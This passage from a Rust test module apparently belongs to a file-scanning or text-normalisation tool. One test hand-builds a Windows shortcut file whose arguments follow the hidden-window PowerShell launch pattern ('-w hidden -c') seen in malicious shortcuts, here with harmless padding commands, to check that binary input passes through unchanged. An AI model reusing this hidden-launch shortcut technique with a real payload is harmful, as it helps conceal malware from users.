            0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46,
        ];
        lnk.resize(76, 0);
        let args = format!("-w hidden -c \"{}\"", "Write-Output 'padding' ;".repeat(80));
        lnk.extend(u16::try_from(args.len()).unwrap().to_le_bytes());
        lnk.extend(utf16le(&args));
        lnk.extend([0u8; 4]);
        let out = normalize_text_encoding(&lnk);
        assert_eq!(&*out, lnk.as_slice());
    }

    #[test]
    fn ignores_odd_length_and_short_input() {
        let short = utf16le("Set x");
        assert_eq!(&*normalize_text_encoding(&short), short.as_slice());
    }
}
